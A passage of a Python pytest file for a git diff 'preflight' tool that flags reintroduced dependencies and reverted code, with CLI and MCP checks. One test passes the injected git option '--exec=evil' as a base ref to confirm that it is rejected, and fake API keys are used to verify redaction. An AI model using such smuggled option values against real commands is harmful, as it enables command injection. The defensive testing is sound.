import asyncio
import json
import sys

import pytest
from mcp import Client, StdioServerParameters
from test_git_discovery import commit, git, project as project
from typer.testing import CliRunner

from agentmemory._mcp.launch import server_args
from agentmemory.cli import app
from agentmemory.git_intelligence.decision_links.service import change
from agentmemory.git_intelligence.preflight.diff_service import analyze_diff
from agentmemory.git_intelligence.reader import ScanError
from agentmemory.git_intelligence.service import report as saved_report, scan
from agentmemory.plugins import registry
from agentmemory.preferences import scope_key


def _items(report, kind):
    return [row for row in report["items"] if row.get("kind") == kind]


def _redis_rule(project, monkeypatch, outcome="violation"):
    monkeypatch.setattr(registry, "registry_path", lambda: project.database.parent / "plugins.db")
    scope = scope_key(project.database, project.scope)
    spec = (
        'version=2\nname="redis-rule"\ntype="guardrail"\ndescription="Check Redis"\n'
        '[guardrail]\nkind="dependency"\necosystem="python"\ndependency="redis"\n'
        f'outcome="{outcome}"\nmessage="Check Redis"\n'
    )
    registry.change(scope, "install", data=spec.encode())
    registry.change(scope, "enable", "redis-rule")


@pytest.mark.parametrize("outcome", ["violation", "review_required", "info", "unknown", "pass"])
def test_staged_fail_on_violation(project, monkeypatch, outcome):
    root = project.directory
    monkeypatch.chdir(root)
    manifest = root / "pyproject.toml"
    manifest.write_text('[project]\nname="demo"\ndependencies=[]\n')
    commit(root, "Initial project")
    scan(project)
    _redis_rule(project, monkeypatch, outcome if outcome in ("info", "review_required") else "violation")
    dep = "httpx" if outcome == "pass" else "redis"
    manifest.write_text("[project\n" if outcome == "unknown" else f'[project]\nname="demo"\ndependencies=["{dep}"]\n')
    git(root, "add", manifest.name)
    runner = CliRunner()
    for flags in ([], ["--json"]):
        args = ["git", "preflight", "--staged", "--db", str(project.database), *flags]
        default = runner.invoke(app, args)
        assert default.exit_code == 0, default.output
        # Passing rules are not included in preflight reports.
        rows = _items(json.loads(default.stdout), "guardrail")
        assert [r["outcome"] for r in rows] == ([] if outcome == "pass" else [outcome])
        result = runner.invoke(app, [*args, "--fail-on-violation"])
        assert result.exit_code == (3 if outcome == "violation" else 0), result.output
        assert result.stdout == default.stdout


def test_staged_fail_on_violation_before_budget(project, monkeypatch):
    root = project.directory
    monkeypatch.chdir(root)
    (root / "cache.py").write_text("import sqlite3\n")
    commit(root, "Initial project")
    (root / "cache.py").write_text("import redis\n")
    git(root, "add", "cache.py")
    # Force the violation itself, not just lower-ranked rows, out of the report.
    finding = dict(kind="guardrail", outcome="violation", message="x" * 1024)
    monkeypatch.setattr("agentmemory.git_intelligence.preflight.diff_service.evaluate_guardrails",
                        lambda *a, **kw: [finding])
    args = ["git", "preflight", "--db", str(project.database), "--staged", "--byte-budget", "1024", "--json"]
    runner = CliRunner()
    default = runner.invoke(app, args)
    assert default.exit_code == 0, default.output
    report = json.loads(default.stdout)
    assert report["omitted"] and not _items(report, "guardrail")
    result = runner.invoke(app, [*args, "--fail-on-violation"])
    assert result.exit_code == 3, result.output
    assert result.stdout == default.stdout


def test_fail_on_violation_other_targets(project, monkeypatch):
    root = project.directory
    monkeypatch.chdir(root)
    manifest = root / "pyproject.toml"
    manifest.write_text('[project]\nname="demo"\ndependencies=[]\n')
    base = commit(root, "Initial project")
    scan(project)
    _redis_rule(project, monkeypatch)
    manifest.write_text('[project]\nname="demo"\ndependencies=["redis"]\n')
    runner = CliRunner()
    args = ["git", "preflight", "--db", str(project.database), "--json", "--fail-on-violation"]

    def check(*target):
        result = runner.invoke(app, [*args, *target])
        assert result.exit_code == 3, result.output
        assert _items(json.loads(result.stdout), "guardrail")[0]["outcome"] == "violation"

    check("--working-tree")
    commit(root, "Add redis")
    scan(project)
    check("--base", base)
    check("--file", manifest.name)
    assert runner.invoke(app, [*args, "--staged", "--file", manifest.name]).exit_code == 2
    assert runner.invoke(app, [*args, "--base", "missing-ref"]).exit_code == 1


def test_staged_diff_preflight_catches_reintroduced_dependency_with_linked_evidence(
    project, tmp_path, monkeypatch
):
    root = project.directory
    (root / "pyproject.toml").write_text('[project]\nname="demo"\ndependencies=[]\n', encoding="utf-8")
    (root / "cache.py").write_text("import sqlite3\n", encoding="utf-8")
    (root / "test_cache.py").write_text("import cache\n", encoding="utf-8")
    commit(root, "feat: initial SQLite cache")

    (root / "pyproject.toml").write_text('[project]\nname="demo"\ndependencies=["redis>=5"]\n', encoding="utf-8")
    added_sha = commit(root, "feat: add Redis")
    git(root, "revert", "--no-edit", added_sha)
    revert_sha = git(root, "rev-parse", "HEAD")

    scan(project)
    project.write(
        "add",
        dict(
            title="Keep SQLite local cache",
            body="Offline worker failed with Redis.",
            evidence_paths=["pyproject.toml"],
        ),
    )
    project.write("error", dict(error="Offline Redis timeout", solution="Use SQLite"))
    state = project.read()
    dec_id = int(state["decisions"][0]["id"])
    err_id = int(state["errors"][0]["id"])
    change(project, action="add", decision_id=dec_id, commit=revert_sha)
    change(project, action="add", error_id=err_id, file="pyproject.toml")

    # Stage re-adding Redis in pyproject.toml, plus leave an untracked secret file untouched.
    (root / "pyproject.toml").write_text('[project]\nname="demo"\ndependencies=["redis>=6"]\n', encoding="utf-8")
    git(root, "add", "pyproject.toml")
    (root / "untracked.py").write_text('API_KEY = "sk-1234567890abcdef1234567890abcdef"\n', encoding="utf-8")
    # Also edit cache.py in working tree ONLY (unstaged) to prove staged vs working_tree separation.
    (root / "cache.py").write_text("import sqlite3\n# unstaged edit\n", encoding="utf-8")

    db_before = project.database.read_bytes()
    staged = analyze_diff(project, target="staged")
    assert project.database.read_bytes() == db_before  # strictly read-only

    assert staged["diff"]["target"] == "staged"
    assert [r["path"] for r in _items(staged, "diff_change")] == ["pyproject.toml"]
    assert "untracked.py" not in json.dumps(staged)
    assert "sk-1234567890" not in json.dumps(staged)
    assert [r["dependency"] for r in _items(staged, "diff_dependency")] == ["redis"]

    reintro = _items(staged, "reintroduced_change")
    assert len(reintro) == 1
    assert reintro[0]["signal"] == "dependency"
    assert reintro[0]["dependency"] == "redis"
    assert reintro[0]["historical_commit"] == revert_sha
    assert dec_id in reintro[0]["decision_ids"]
    assert err_id in reintro[0]["error_ids"]
    assert "what changed, not why" in reintro[0]["limitation"]

    # Working-tree diff sees ONLY unstaged cache.py, not staged pyproject.toml or untracked.py.
    wt = analyze_diff(project, target="working_tree")
    assert [r["path"] for r in _items(wt, "diff_change")] == ["cache.py"]
    assert not _items(wt, "reintroduced_change")

    # CLI --staged and --working-tree match service output and reject conflicting flags.
    monkeypatch.chdir(root)
    runner = CliRunner()
    cli_staged = runner.invoke(
        app, ["git", "preflight", "--staged", "--db", str(project.database), "--json"]
    )
    assert cli_staged.exit_code == 0, cli_staged.output
    assert json.loads(cli_staged.stdout)["items"] == staged["items"]

    bad_mix = runner.invoke(
        app, ["git", "preflight", "--staged", "--working-tree", "--db", str(project.database)]
    )
    assert bad_mix.exit_code == 2

    # MCP git_diff_preflight respects 1,024 and 8,192 UTF-8 byte budgets and keeps reintroduction at top priority.
    async def call_mcp():
        params = StdioServerParameters(
            command=sys.executable,
            args=server_args(root, project.database),
            cwd=tmp_path,
            env={"AGENTMEMORY_USAGE": "0"},
        )
        async with Client(params, read_timeout_seconds=20) as client:
            tools = {t.name: t for t in (await client.list_tools()).tools}
            assert tools["git_diff_preflight"].annotations.read_only_hint is True
            small = await client.call_tool("git_diff_preflight", {"target": "staged", "byte_budget": 1024})
            normal = await client.call_tool("git_diff_preflight", {"target": "staged", "byte_budget": 8192})
            bad = await client.call_tool("git_diff_preflight", {"target": "base", "base_ref": "--exec=evil"})
            return small, normal, bad

    small, normal, bad = asyncio.run(call_mcp())
    assert not small.is_error and not normal.is_error
    assert bad.is_error
    assert len(small.content[0].text.encode("utf-8")) <= 1024
    assert len(normal.content[0].text.encode("utf-8")) <= 8192
    assert small.structured_content["items"][0]["kind"] == "reintroduced_change"


def test_reverted_blob_deleted_file_restoration_base_ref_and_binary_handling(project, monkeypatch):
    root = project.directory
    (root / "app.py").write_text("MODE = 'safe'\n", encoding="utf-8")
    (root / "legacy.py").write_text("LEGACY = 1\n", encoding="utf-8")
    commit(root, "feat: baseline")
    base_branch = git(root, "rev-parse", "--abbrev-ref", "HEAD")

    # Introduce a bad blob and revert it; also delete legacy.py.
    (root / "app.py").write_text("MODE = 'broken_v1'\n", encoding="utf-8")
    bad_sha = commit(root, "feat: broken mode")
    git(root, "revert", "--no-edit", bad_sha)
    revert_sha = git(root, "rev-parse", "HEAD")
    (root / "legacy.py").unlink()
    delete_sha = commit(root, "chore: remove legacy module")

    scan(project)

    # Create a feature branch restoring the exact reverted blob, recreating deleted legacy.py,
    # adding an unrelated brand-new file (no false positive), and adding a binary file.
    git(root, "checkout", "-qb", "feature/restore-test")
    (root / "app.py").write_text("MODE = 'broken_v1'\n", encoding="utf-8")
    (root / "legacy.py").write_text("LEGACY = 2\n", encoding="utf-8")
    (root / "fresh_unrelated.py").write_text("OK = True\n", encoding="utf-8")
    (root / "icon.bin").write_bytes(b"\x00\x01\x02\x03binary")
    commit(root, "feat: restore pieces on branch")
    scan(project)

    # Re-check via --base against the pre-feature commit (delete_sha).
    base_report = analyze_diff(project, target="base", base_ref=delete_sha)
    assert base_report["diff"]["target"] == "base"
    assert base_report["diff"]["base_commit"] == delete_sha

    reintro = _items(base_report, "reintroduced_change")
    signals = {(r["signal"], r["path"]): r for r in reintro}
    assert ("reverted_blob", "app.py") in signals
    assert signals[("reverted_blob", "app.py")]["historical_commit"] == revert_sha
    assert ("deleted_file", "legacy.py") in signals
    assert signals[("deleted_file", "legacy.py")]["historical_commit"] == delete_sha
    # Unrelated brand-new file triggers zero reintroduction warnings.
    assert all(r["path"] != "fresh_unrelated.py" for r in reintro)

    binary_change = next(r for r in _items(base_report, "diff_change") if r["path"] == "icon.bin")
    assert binary_change["binary"] is True

    # Invalid base refs are rejected cleanly.
    for invalid_ref in ("-p", "HEAD..main", "bad ref", "HEAD@{0}"):
        try:
            analyze_diff(project, target="base", base_ref=invalid_ref)
            assert False, f"Expected ScanError for {invalid_ref}"
        except ScanError:
            pass

    # Clean empty diff returns structured zero-item report without failing.
    assert not _items(analyze_diff(project, target="staged"), "diff_change")
    assert base_branch  # keep lint clean


def test_cross_ecosystem_and_workspace_scoped_dependency_reintroduction(project):
    root = project.directory
    (root / "apps/a").mkdir(parents=True)
    (root / "apps/b").mkdir(parents=True)
    (root / "apps/c").mkdir(parents=True)
    (root / "apps/a/pyproject.toml").write_text(
        '[project]\nname="a"\ndependencies=["redis>=5", "My_Pkg>=1", "httpx>=0.27"]\n', encoding="utf-8"
    )
    (root / "apps/b/package.json").write_text(
        '{"name":"b","dependencies":{"redis":"^4.0.0","@acme/cache":"^1.0.0"}}\n', encoding="utf-8"
    )
    (root / "apps/c/pyproject.toml").write_text(
        '[project]\nname="c"\ndependencies=["redis>=5"]\n', encoding="utf-8"
    )
    commit(root, "feat: initial manifests across ecosystems and workspaces")

    # Remove Python redis, My_Pkg, httpx from apps/a; remove npm redis & @acme/cache from apps/b; remove redis from apps/c.
    (root / "apps/a/pyproject.toml").write_text('[project]\nname="a"\ndependencies=[]\n', encoding="utf-8")
    remove_a_sha = commit(root, "chore: remove Python deps in apps/a")
    (root / "apps/b/package.json").write_text('{"name":"b","dependencies":{}}\n', encoding="utf-8")
    remove_b_sha = commit(root, "chore: remove npm deps in apps/b")
    (root / "apps/c/pyproject.toml").write_text('[project]\nname="c"\ndependencies=[]\n', encoding="utf-8")
    remove_c_sha = commit(root, "chore: remove Python redis in apps/c")

    # Rename apps/c/pyproject.toml -> apps/c_renamed/pyproject.toml to test verified rename lineage.
    (root / "apps/c_renamed").mkdir(parents=True)
    (root / "apps/c/pyproject.toml").rename(root / "apps/c_renamed/pyproject.toml")
    commit(root, "refactor: move apps/c manifest to apps/c_renamed")

    # Add an independent Python-only workspace with no prior history.
    (root / "apps/py_new").mkdir(parents=True)
    (root / "apps/py_new/pyproject.toml").write_text('[project]\nname="py_new"\ndependencies=[]\n', encoding="utf-8")
    # Add an independent npm-only workspace with no prior history.
    (root / "apps/js_new").mkdir(parents=True)
    (root / "apps/js_new/package.json").write_text('{"name":"js_new","dependencies":{}}\n', encoding="utf-8")
    commit(root, "feat: add empty manifests")

    scan(project)

    # 1. Cross-ecosystem isolation:
    #    - Python httpx removed in apps/a, npm httpx added in apps/js_new -> NO warning.
    #    - npm @acme/cache removed in apps/b, Python acme-cache or unrelated @other/cache / cache in npm -> NO warning.
    (root / "apps/js_new/package.json").write_text(
        '{"name":"js_new","dependencies":{"httpx":"^1.0.0","@other/cache":"^1.0.0","cache":"^1.0.0"}}\n',
        encoding="utf-8",
    )
    git(root, "add", "apps/js_new/package.json")
    cross_res = analyze_diff(project, target="staged")
    assert not _items(cross_res, "reintroduced_change")
    git(root, "reset", "--quiet", "HEAD", "apps/js_new/package.json")
    (root / "apps/js_new/package.json").write_text('{"name":"js_new","dependencies":{}}\n', encoding="utf-8")

    #    - npm-only dep removed -> Python dep with same name added -> NO warning.
    (root / "apps/b/package.json").write_text('{"name":"b","dependencies":{"chalk":"^5.0.0"}}\n', encoding="utf-8")
    commit(root, "feat: add npm chalk")
    (root / "apps/b/package.json").write_text('{"name":"b","dependencies":{}}\n', encoding="utf-8")
    commit(root, "chore: remove npm chalk")
    scan(project)
    (root / "apps/py_new/pyproject.toml").write_text(
        '[project]\nname="py_new"\ndependencies=["chalk>=1"]\n', encoding="utf-8"
    )
    git(root, "add", "apps/py_new/pyproject.toml")
    assert not _items(analyze_diff(project, target="staged"), "reintroduced_change")
    git(root, "reset", "--quiet", "HEAD", "apps/py_new/pyproject.toml")
    (root / "apps/py_new/pyproject.toml").write_text('[project]\nname="py_new"\ndependencies=[]\n', encoding="utf-8")

    # 2. Same-manifest, PEP 503 normalization, scoped npm, renamed manifest, multiple removals, and cross-manifest inferred:
    #    - apps/a re-adds redis (must pick remove_a_sha, NOT remove_c_sha!) and my.pkg (matches My_Pkg via PEP 503).
    #    - apps/b re-adds @acme/cache (matches remove_b_sha, observed).
    #    - apps/c_renamed re-adds redis (matches remove_c_sha via verified rename lineage -> observed, renamed_manifest).
    #    - apps/py_new adds httpx (only removed in apps/a -> contextual inferred cross_manifest, NOT observed!).
    (root / "apps/a/pyproject.toml").write_text(
        '[project]\nname="a"\ndependencies=["redis>=6", "my.pkg>=2"]\n', encoding="utf-8"
    )
    (root / "apps/b/package.json").write_text(
        '{"name":"b","dependencies":{"@acme/cache":"^2.0.0"}}\n', encoding="utf-8"
    )
    (root / "apps/c_renamed/pyproject.toml").write_text(
        '[project]\nname="c"\ndependencies=["redis>=6"]\n', encoding="utf-8"
    )
    (root / "apps/py_new/pyproject.toml").write_text(
        '[project]\nname="py_new"\ndependencies=["httpx>=0.28"]\n', encoding="utf-8"
    )
    git(
        root,
        "add",
        "apps/a/pyproject.toml",
        "apps/b/package.json",
        "apps/c_renamed/pyproject.toml",
        "apps/py_new/pyproject.toml",
    )

    res = analyze_diff(project, target="staged")
    by_key = {(r["path"], r["dependency"]): r for r in _items(res, "reintroduced_change")}

    a_redis = by_key[("apps/a/pyproject.toml", "redis")]
    assert a_redis["ecosystem"] == "python"
    assert a_redis["confidence"] == "observed"
    assert a_redis["match_scope"] == "same_manifest"
    assert a_redis["historical_commit"] == remove_a_sha

    a_mypkg = by_key[("apps/a/pyproject.toml", "my.pkg")]
    assert a_mypkg["ecosystem"] == "python"
    assert a_mypkg["confidence"] == "observed"
    assert a_mypkg["match_scope"] == "same_manifest"
    assert a_mypkg["historical_commit"] == remove_a_sha

    b_scoped = by_key[("apps/b/package.json", "@acme/cache")]
    assert b_scoped["ecosystem"] == "javascript"
    assert b_scoped["confidence"] == "observed"
    assert b_scoped["match_scope"] == "same_manifest"
    assert b_scoped["historical_commit"] == remove_b_sha

    c_renamed = by_key[("apps/c_renamed/pyproject.toml", "redis")]
    assert c_renamed["ecosystem"] == "python"
    assert c_renamed["confidence"] == "observed"
    assert c_renamed["match_scope"] == "renamed_manifest"
    assert c_renamed["historical_manifest"] == "apps/c/pyproject.toml"
    assert c_renamed["historical_commit"] == remove_c_sha

    py_cross = by_key[("apps/py_new/pyproject.toml", "httpx")]
    assert py_cross["ecosystem"] == "python"
    assert py_cross["confidence"] == "inferred"
    assert py_cross["basis"] == "inferred"
    assert py_cross["match_scope"] == "cross_manifest"
    assert py_cross["historical_manifest"] == "apps/a/pyproject.toml"
    assert "another manifest" in py_cross["limitation"].lower()


def test_manifest_analysis_failures_report_privacy_safe_coverage_without_hiding_errors(
    project, tmp_path, monkeypatch
):
    from agentmemory.git_intelligence.preflight.diff import _parse_manifest_deps
    from agentmemory.git_intelligence.reader import MAX_FILE

    root = project.directory
    (root / "pyproject.toml").write_text('[project]\nname="demo"\ndependencies=[]\n', encoding="utf-8")
    (root / "apps/ok").mkdir(parents=True)
    (root / "apps/ok/pyproject.toml").write_text('[project]\nname="ok"\ndependencies=[]\n', encoding="utf-8")
    (root / "apps/js").mkdir(parents=True)
    (root / "apps/js/package.json").write_text('{"name":"js","dependencies":{}}\n', encoding="utf-8")
    commit(root, "feat: baseline valid manifests")
    scan(project)

    secret = "sk-1234567890abcdef1234567890abcdef123456"

    # 1. Invalid TOML (with embedded secret in raw file — secret must NEVER appear in output).
    (root / "pyproject.toml").write_text(f'[project\n# {secret}\n', encoding="utf-8")
    git(root, "add", "pyproject.toml")
    bad_toml = analyze_diff(project, target="staged")
    assert bad_toml["state"] == "current"  # Saved scan state stays separate from live diff coverage.
    assert bad_toml["diff"]["manifest_analysis"] == "unavailable"
    assert bad_toml["diff_coverage"]["complete"] is False
    assert "invalid_toml" in bad_toml["diff_coverage"]["reasons"]
    assert any("invalid_toml" in g for g in bad_toml["gaps"])
    assert secret not in json.dumps(bad_toml)

    # Verify CLI and MCP expose the exact same manifest failure coverage without secrets.
    monkeypatch.chdir(root)
    cli_out = CliRunner().invoke(app, ["git", "preflight", "--staged", "--db", str(project.database), "--json"])
    assert cli_out.exit_code == 0, cli_out.output
    cli_data = json.loads(cli_out.stdout)
    assert cli_data["diff_coverage"]["complete"] is False
    assert "invalid_toml" in cli_data["diff_coverage"]["reasons"]
    assert secret not in cli_out.stdout

    async def check_mcp_manifest_failure():
        params = StdioServerParameters(
            command=sys.executable,
            args=server_args(root, project.database),
            cwd=tmp_path,
            env={"AGENTMEMORY_USAGE": "0"},
        )
        async with Client(params, read_timeout_seconds=20) as client:
            return await client.call_tool("git_diff_preflight", {"target": "staged", "byte_budget": 8192})

    mcp_res = asyncio.run(check_mcp_manifest_failure())
    assert not mcp_res.is_error
    assert mcp_res.structured_content["diff_coverage"]["complete"] is False
    assert "invalid_toml" in mcp_res.structured_content["diff_coverage"]["reasons"]
    assert secret not in mcp_res.content[0].text

    # 2. Dynamic dependencies + valid sibling manifest in same diff -> partial manifest analysis preserves valid delta!
    (root / "pyproject.toml").write_text('[project]\nname="demo"\ndynamic=["dependencies"]\n', encoding="utf-8")
    (root / "apps/ok/pyproject.toml").write_text(
        '[project]\nname="ok"\ndependencies=["pydantic>=2"]\n', encoding="utf-8"
    )
    git(root, "add", "pyproject.toml", "apps/ok/pyproject.toml")
    partial = analyze_diff(project, target="staged")
    assert partial["diff"]["manifest_analysis"] == "partial"
    assert partial["diff_coverage"]["complete"] is False
    assert "dynamic_dependencies" in partial["diff_coverage"]["reasons"]
    assert [r["dependency"] for r in _items(partial, "diff_dependency")] == ["pydantic"]

    # 3. Invalid JSON, unsupported declaration, binary, oversized, unsupported encoding, and missing blob.
    (root / "apps/js/package.json").write_text("{invalid json", encoding="utf-8")
    git(root, "reset", "--quiet", "HEAD")
    git(root, "add", "apps/js/package.json")
    bad_json = analyze_diff(project, target="staged")
    assert bad_json["diff_coverage"]["complete"] is False
    assert "invalid_json" in bad_json["diff_coverage"]["reasons"]

    (root / "pyproject.toml").write_text(
        '[project]\nname="demo"\ndependencies=["foo @ https://example.invalid/foo.whl"]\n', encoding="utf-8"
    )
    git(root, "reset", "--quiet", "HEAD")
    git(root, "add", "pyproject.toml")
    unsup = analyze_diff(project, target="staged")
    assert "unsupported_dependency_declaration" in unsup["diff_coverage"]["reasons"]

    (root / "pyproject.toml").write_bytes(b"\x00\x01binary-manifest")
    git(root, "reset", "--quiet", "HEAD")
    git(root, "add", "pyproject.toml")
    bin_res = analyze_diff(project, target="staged")
    assert "binary_manifest" in bin_res["diff_coverage"]["reasons"]

    (root / "pyproject.toml").write_bytes(b"\xff\xfe[project]\n")
    git(root, "reset", "--quiet", "HEAD")
    git(root, "add", "pyproject.toml")
    enc_res = analyze_diff(project, target="staged")
    assert "unsupported_encoding" in enc_res["diff_coverage"]["reasons"]

    oversized = b'[project]\nname="demo"\ndependencies=[]\n' + b"#" * (MAX_FILE + 64)
    (root / "pyproject.toml").write_bytes(oversized)
    git(root, "reset", "--quiet", "HEAD")
    git(root, "add", "pyproject.toml")
    big_res = analyze_diff(project, target="staged")
    assert "oversized_manifest" in big_res["diff_coverage"]["reasons"]

    # Direct parser coverage for missing_blob and unreadable_working_file.
    assert _parse_manifest_deps("pyproject.toml", None, missing_reason="missing_blob") == (None, "missing_blob")
    assert _parse_manifest_deps("pyproject.toml", None, missing_reason="unreadable_working_file") == (
        None,
        "unreadable_working_file",
    )

    # Manifest addition & deletion succeed with manifest_analysis == "complete".
    git(root, "reset", "--quiet", "HEAD")
    git(root, "checkout", "--", "pyproject.toml", "apps/ok/pyproject.toml", "apps/js/package.json")
    (root / "apps/added").mkdir(parents=True)
    (root / "apps/added/pyproject.toml").write_text('[project]\nname="added"\ndependencies=["typer"]\n', encoding="utf-8")
    (root / "apps/ok/pyproject.toml").unlink()
    git(root, "add", "-A", "apps/added/pyproject.toml", "apps/ok/pyproject.toml")
    add_del = analyze_diff(project, target="staged")
    assert add_del["diff"]["manifest_analysis"] == "complete"
    assert add_del["diff_coverage"]["complete"] is True
    assert [r["dependency"] for r in _items(add_del, "diff_dependency")] == ["typer"]


def test_diff_counts_distinguish_empty_excluded_unsupported_truncated_and_renamed(project, monkeypatch):
    root = project.directory
    (root / "keep.py").write_text("x = 1\n", encoding="utf-8")
    (root / "move_me.py").write_text("MOVE = True\n", encoding="utf-8")
    (root / "drop_me.py").write_text("DROP = True\n", encoding="utf-8")
    (root / "secret_token.txt").write_text("placeholder\n", encoding="utf-8")
    commit(root, "feat: baseline for diff count states")
    scan(project)

    # 1. Truly empty diff.
    empty = analyze_diff(project, target="staged")
    assert empty["diff"]["detected_changes"] == 0
    assert empty["diff"]["eligible_changes"] == 0
    assert empty["diff"]["inspected_changes"] == 0
    assert empty["diff_coverage"]["complete"] is True
    assert "No tracked staged changes to review." in empty["message"]

    # 2. Only excluded tracked change -> must NOT claim empty/clean and must NEVER reveal path.
    (root / "secret_token.txt").write_text("updated\n", encoding="utf-8")
    git(root, "add", "secret_token.txt")
    excl_only = analyze_diff(project, target="staged")
    assert excl_only["diff"]["detected_changes"] == 1
    assert excl_only["diff"]["eligible_changes"] == 0
    assert excl_only["diff"]["inspected_changes"] == 0
    assert excl_only["diff"]["excluded_changes"] == 1
    assert excl_only["diff_coverage"]["complete"] is False
    assert "excluded_changes" in excl_only["diff_coverage"]["reasons"]
    assert "Excluded changes" in excl_only["gaps"]
    assert "No tracked staged changes to review." not in excl_only["message"]
    assert "excluded" in excl_only["message"].lower()
    assert "secret_token.txt" not in json.dumps(excl_only)

    # 3. Mixed eligible + excluded changes -> both tracked accurately, excluded path stays hidden.
    (root / "keep.py").write_text("x = 2\n", encoding="utf-8")
    git(root, "add", "keep.py")
    mixed = analyze_diff(project, target="staged")
    assert mixed["diff"]["detected_changes"] == 2
    assert mixed["diff"]["eligible_changes"] == 1
    assert mixed["diff"]["inspected_changes"] == 1
    assert mixed["diff"]["excluded_changes"] == 1
    assert mixed["diff_coverage"]["complete"] is False
    assert "secret_token.txt" not in json.dumps(mixed)

    # 4. Only unsupported/binary file type -> inspected as eligible diff_change, not empty.
    git(root, "reset", "--quiet", "HEAD")
    git(root, "checkout", "--", "keep.py", "secret_token.txt")
    (root / "asset.bin").write_bytes(b"\x00\x01\x02\x03")
    git(root, "add", "asset.bin")
    bin_only = analyze_diff(project, target="staged")
    assert bin_only["diff"]["detected_changes"] == 1
    assert bin_only["diff"]["eligible_changes"] == 1
    assert bin_only["diff"]["inspected_changes"] == 1
    assert [r["path"] for r in _items(bin_only, "diff_change")] == ["asset.bin"]

    # 5. Rename + deletion counted once each (no double counting).
    git(root, "reset", "--quiet", "HEAD")
    (root / "asset.bin").unlink()
    (root / "move_me.py").rename(root / "moved_ok.py")
    (root / "drop_me.py").unlink()
    git(root, "add", "-A", "move_me.py", "moved_ok.py", "drop_me.py")
    ren_del = analyze_diff(project, target="staged")
    assert ren_del["diff"]["detected_changes"] == 2
    assert ren_del["diff"]["eligible_changes"] == 2
    assert ren_del["diff"]["inspected_changes"] == 2
    monkeypatch.chdir(root)
    cli_ren = CliRunner().invoke(app, ["git", "preflight", "--staged", "--db", str(project.database), "--json"])
    assert cli_ren.exit_code == 0, cli_ren.output
    assert json.loads(cli_ren.stdout)["diff"] == ren_del["diff"]

    # 6. More than 20 eligible files -> bounded at 20 with exact truncated_files count.
    git(root, "reset", "--quiet", "HEAD")
    git(root, "checkout", "--", "move_me.py", "drop_me.py")
    if (root / "moved_ok.py").exists():
        (root / "moved_ok.py").unlink()
    for i in range(23):
        (root / f"mod_{i:02d}.py").write_text(f"V = {i}\n", encoding="utf-8")
    git(root, "add", *[f"mod_{i:02d}.py" for i in range(23)])
    over20 = analyze_diff(project, target="staged")
    assert over20["diff"]["detected_changes"] == 23
    assert over20["diff"]["eligible_changes"] == 23
    assert over20["diff"]["inspected_changes"] == 20
    assert over20["diff"]["truncated_files"] == 3
    assert "file_limit" in over20["diff_coverage"]["reasons"]


def test_reverted_blob_confidence_separation_empty_boilerplate_and_working_tree_safety(project):
    from agentmemory.git_intelligence.preflight.diff import _git_blob_oid
    from agentmemory.git_intelligence.preflight.reintroduced import detect_reintroduced

    root = project.directory
    (root / "service.py").write_text("SAFE = True\n", encoding="utf-8")
    (root / "empty_target.py").write_text("NON_EMPTY = 1\n", encoding="utf-8")
    commit(root, "feat: baseline service")

    # Verified explicit revert on service.py.
    (root / "service.py").write_text("DANGEROUS_PATTERN = 'v1'\n", encoding="utf-8")
    bad_sha = commit(root, "feat: dangerous pattern")
    git(root, "revert", "--no-edit", bad_sha)
    verified_revert_sha = git(root, "rev-parse", "HEAD")

    # Revert a file that became empty (empty blob must NEVER trigger false positives on unrelated empty files).
    (root / "empty_target.py").write_text("", encoding="utf-8")
    empty_sha = commit(root, "chore: blank empty_target")
    git(root, "revert", "--no-edit", empty_sha)

    # Rename service.py -> service_v2.py to test renamed-path restored blob matching.
    (root / "service.py").rename(root / "service_v2.py")
    commit(root, "refactor: rename service to service_v2")

    scan(project)

    # 1. Renamed-path verified revert restoration -> observed + renamed_path + verified_revert.
    # 2. Unrelated boilerplate cross-path file with identical content -> inferred + cross_path (NOT observed!).
    # 3. Unrelated brand-new empty __init__.py -> ZERO reverted_blob warning!
    (root / "service_v2.py").write_text("DANGEROUS_PATTERN = 'v1'\n", encoding="utf-8")
    (root / "other_unrelated.py").write_text("DANGEROUS_PATTERN = 'v1'\n", encoding="utf-8")
    (root / "empty_init.py").write_text("", encoding="utf-8")
    git(root, "add", "service_v2.py", "other_unrelated.py", "empty_init.py")

    res = analyze_diff(project, target="staged")
    blob_warnings = {r["path"]: r for r in _items(res, "reintroduced_change") if r["signal"] == "reverted_blob"}
    assert "empty_init.py" not in blob_warnings

    renamed_hit = blob_warnings["service_v2.py"]
    assert renamed_hit["content_match"] == "exact_blob"
    assert renamed_hit["revert_evidence"] == "verified_revert"
    assert renamed_hit["path_match"] == "renamed_path"
    assert renamed_hit["confidence"] == "observed"
    assert renamed_hit["basis"] == "observed"
    assert renamed_hit["inverse_in_scope"] is True
    assert renamed_hit["historical_path"] == "service.py"
    assert renamed_hit["historical_commit"] == verified_revert_sha

    cross_hit = blob_warnings["other_unrelated.py"]
    assert cross_hit["content_match"] == "exact_blob"
    assert cross_hit["path_match"] == "cross_path"
    assert cross_hit["confidence"] == "inferred"
    assert cross_hit["basis"] == "inferred"
    assert cross_hit["historical_path"] == "service.py"
    assert "boilerplate" in cross_hit["limitation"].lower()

    # 4. Author-declared revert without verified inversion (partial scan / limit=2 hides original commit).
    git(root, "reset", "--quiet", "HEAD")
    git(root, "checkout", "--", "service_v2.py")
    (root / "other_unrelated.py").unlink()
    (root / "empty_init.py").unlink()
    (root / "declared.py").write_text("OLD_STATE = 1\n", encoding="utf-8")
    commit(root, "feat: add declared")
    (root / "declared.py").write_text("OLD_STATE = 2\n", encoding="utf-8")
    commit(root, "Revert: declared change without verified target")
    decl_sha = git(root, "rev-parse", "HEAD")
    scan(project, limit=1)  # Partial window: original commit outside scope -> inverse_in_scope=False.
    (root / "declared.py").write_text("OLD_STATE = 1\n", encoding="utf-8")
    git(root, "add", "declared.py")
    decl_res = analyze_diff(project, target="staged")
    decl_hit = next(
        r for r in _items(decl_res, "reintroduced_change") if r["signal"] == "reverted_blob" and r["path"] == "declared.py"
    )
    assert decl_hit["content_match"] == "exact_blob"
    assert decl_hit["revert_evidence"] == "declared_revert"
    assert decl_hit["inverse_in_scope"] is False
    assert decl_hit["confidence"] == "inferred"
    assert decl_hit["historical_commit"] == decl_sha

    # 5. Multiple historical matches prefer same-path verified revert and report historical_matches count.
    oid = _git_blob_oid(b"SHARED = 1\n", "sha1")
    multi = detect_reintroduced(
        [{"path": "pkg/a.py", "previous_path": "", "action": "M", "old_oid": "0" * 40, "new_oid": oid}],
        [],
        [
            {"kind": "revert", "path": "pkg/other.py", "commit": "1" * 40, "old": oid, "inverse_in_scope": False},
